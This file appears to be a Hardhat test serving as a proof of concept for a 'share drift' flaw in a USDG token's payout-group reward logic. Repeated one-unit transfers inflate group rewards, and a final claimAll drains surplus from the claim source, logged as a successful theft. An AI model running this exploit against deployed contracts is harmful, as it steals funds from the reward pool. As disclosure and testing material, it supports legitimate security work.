const { expect } = require("chai");
const { ethers, upgrades } = require("hardhat");

describe("PoC: Share Drift Vulnerability", function () {
  let usdg;
  let supplyControl;
  let admin, pauser, assetProtector, claimSource, userA, userB;
  let multAdmin, multRateAdmin, payoutGroupAdmin, payoutGroupRegistrar, claimOperator, claimAdmin;
  let payoutGroupId;
  let multiplierId;

  const DECIMALS = 6;
  const MULT_BASE = 10n ** 12n;
  const RATE_BASE = 10n ** 10n;

  before(async function () {
    [admin, pauser, assetProtector, claimSource, userA, userB, multAdmin, multRateAdmin, payoutGroupAdmin, payoutGroupRegistrar, claimOperator, claimAdmin] = await ethers.getSigners();

    // Deploy SupplyControl
    const SupplyControl = await ethers.getContractFactory("SupplyControl");
    supplyControl = await upgrades.deployProxy(SupplyControl, [admin.address, admin.address, admin.address, []], { initializer: "initialize" });

    // Deploy USDG
    const USDG = await ethers.getContractFactory("USDG");

    const getSelectors = (contract) => {
      const selectors = [];
      contract.interface.forEachFunction((fn) => {
        selectors.push(fn.selector);
      });
      return selectors;
    };

    const payoutGroupFacet = await (await ethers.getContractFactory("PayoutGroupFacet")).deploy();
    const claimableRewardsFacet = await (await ethers.getContractFactory("ClaimableRewardsFacet")).deploy();
    const multiplierMgmtFacet = await (await ethers.getContractFactory("MultiplierMgmtFacet")).deploy();
    const tokenAdminFacet = await (await ethers.getContractFactory("TokenAdminFacet")).deploy();

    const cuts = [
      { facet: await payoutGroupFacet.getAddress(), selectors: getSelectors(payoutGroupFacet) },
      { facet: await claimableRewardsFacet.getAddress(), selectors: getSelectors(claimableRewardsFacet) },
      { facet: await multiplierMgmtFacet.getAddress(), selectors: getSelectors(multiplierMgmtFacet) },
      { facet: await tokenAdminFacet.getAddress(), selectors: getSelectors(tokenAdminFacet) }
    ];

    const v3Roles = {
      multAdmin: multAdmin.address,
      multRateAdmin: multRateAdmin.address,
      payoutGroupAdmin: payoutGroupAdmin.address,
      payoutGroupRegistrar: payoutGroupRegistrar.address,
      claimOperator: claimOperator.address,
      claimAdmin: claimAdmin.address
    };

    // Use deployProxy with unsafeAllow to ignore missing initializers
    usdg = await upgrades.deployProxy(USDG, [
      0, // initialDelay
      admin.address,
      pauser.address,
      assetProtector.address,
      cuts,
      claimSource.address,
      0, // minRate
      ethers.parseUnits("10", 10), // maxRate (1,000% APR)
      v3Roles
    ], {
        initializer: "initialize",
        unsafeAllow: ["constructor", "state-variable-immutable", "missing-initializer"]
    });

    // Setup SupplyControl to allow minting
    const usdgAdminFacet = await ethers.getContractAt("TokenAdminFacet", await usdg.getAddress());
    await usdgAdminFacet.connect(admin).setSupplyControl(await supplyControl.getAddress());

    const TOKEN_CONTRACT_ROLE = await supplyControl.TOKEN_CONTRACT_ROLE();
    await supplyControl.connect(admin).grantRole(TOKEN_CONTRACT_ROLE, await usdg.getAddress());

    await supplyControl.connect(admin).addSupplyController(admin.address, ethers.MaxUint256, ethers.MaxUint256, [], true);

    // Mint tokens to claimSource and userA
    await usdg.connect(admin).mint(claimSource.address, ethers.parseUnits("1000000", DECIMALS));
    await usdg.connect(admin).mint(userA.address, ethers.parseUnits("1000", DECIMALS));
  });

  it("should demonstrate stealing funds from claimSource via share drift", async function () {
    const multiplierMgmt = await ethers.getContractAt("MultiplierMgmtFacet", await usdg.getAddress());
    const payoutGroupFacet = await ethers.getContractAt("PayoutGroupFacet", await usdg.getAddress());
    const claimableFacet = await ethers.getContractAt("ClaimableRewardsFacet", await usdg.getAddress());

    // 1. Create a multiplier with moderate APR
    const APR = RATE_BASE; // 100% APR
    await multiplierMgmt.connect(multAdmin).createMultiplier(APR);
    multiplierId = 1;

    // Set maturity period to 1 second for fast compounding
    await multiplierMgmt.connect(multAdmin).setMaturityPeriod(1);

    // 2. Create Payout Group
    await payoutGroupFacet.connect(payoutGroupRegistrar).createPayoutGroup(multiplierId, userA.address);
    payoutGroupId = 1;

    // 3. Register userA to Group 1
    await payoutGroupFacet.connect(payoutGroupRegistrar).registrarRegisterRewardAddress(payoutGroupId, userA.address);

    console.log("Initial state:");
    console.log("User A balance:", (await usdg.balanceOf(userA.address)).toString());

    // 4. Increase multiplier significantly
    const HIGH_APR = RATE_BASE * 10n; // 1000% APR
    await multiplierMgmt.connect(multAdmin).setMultiplierRateByAPR(multiplierId, HIGH_APR);

    // Wait 1 day
    await ethers.provider.send("evm_increaseTime", [3600 * 24]);
    await ethers.provider.send("evm_mine");

    const m = await multiplierMgmt.getActiveMultiplier(multiplierId);
    console.log("Current multiplier:", m.toString());

    const rewardsA = await payoutGroupFacet.availableRewardsOf(userA.address);
    console.log("User A available rewards:", rewardsA.toString());

    const groupRewards = await payoutGroupFacet.getPayoutGroupAvailableRewards(payoutGroupId);
    console.log("Group 1 available rewards:", groupRewards.toString());

    // 5. Perform many small transfers from userA to userB (unregistered)
    const numTransfers = 500;
    console.log(`Performing ${numTransfers} transfers of 1 unit...`);
    for (let i = 0; i < numTransfers; i++) {
        await usdg.connect(userA).transfer(userB.address, 1);
    }

    const finalRewardsA = await payoutGroupFacet.availableRewardsOf(userA.address);
    console.log("User A final available rewards:", finalRewardsA.toString());

    const finalGroupRewards = await payoutGroupFacet.getPayoutGroupAvailableRewards(payoutGroupId);
    console.log("Group 1 final available rewards:", finalGroupRewards.toString());

    // The drift!
    const drift = finalGroupRewards - finalRewardsA;
    console.log("Drift (Group Rewards - User Rewards):", drift.toString());

    expect(drift).to.be.gt(0);

    // 6. Claim rewards as claimer (User A)
    const claimSourceBalanceBefore = await usdg.balanceOf(claimSource.address);
    const userABalanceBefore = await usdg.balanceOf(userA.address);

    // claimAll claims finalGroupRewards
    await claimableFacet.connect(userA).claimAll(payoutGroupId);

    const claimSourceBalanceAfter = await usdg.balanceOf(claimSource.address);
    const userABalanceAfter = await usdg.balanceOf(userA.address);

    console.log("Claim Source lost:", (claimSourceBalanceBefore - claimSourceBalanceAfter).toString());
    console.log("User A gained:", (userABalanceAfter - userABalanceBefore).toString());

    expect(userABalanceAfter - userABalanceBefore).to.equal(finalGroupRewards);
    expect(finalGroupRewards).to.be.gt(finalRewardsA);

    console.log("SUCCESS: Stole " + drift.toString() + " units from claimSource!");
  });
});
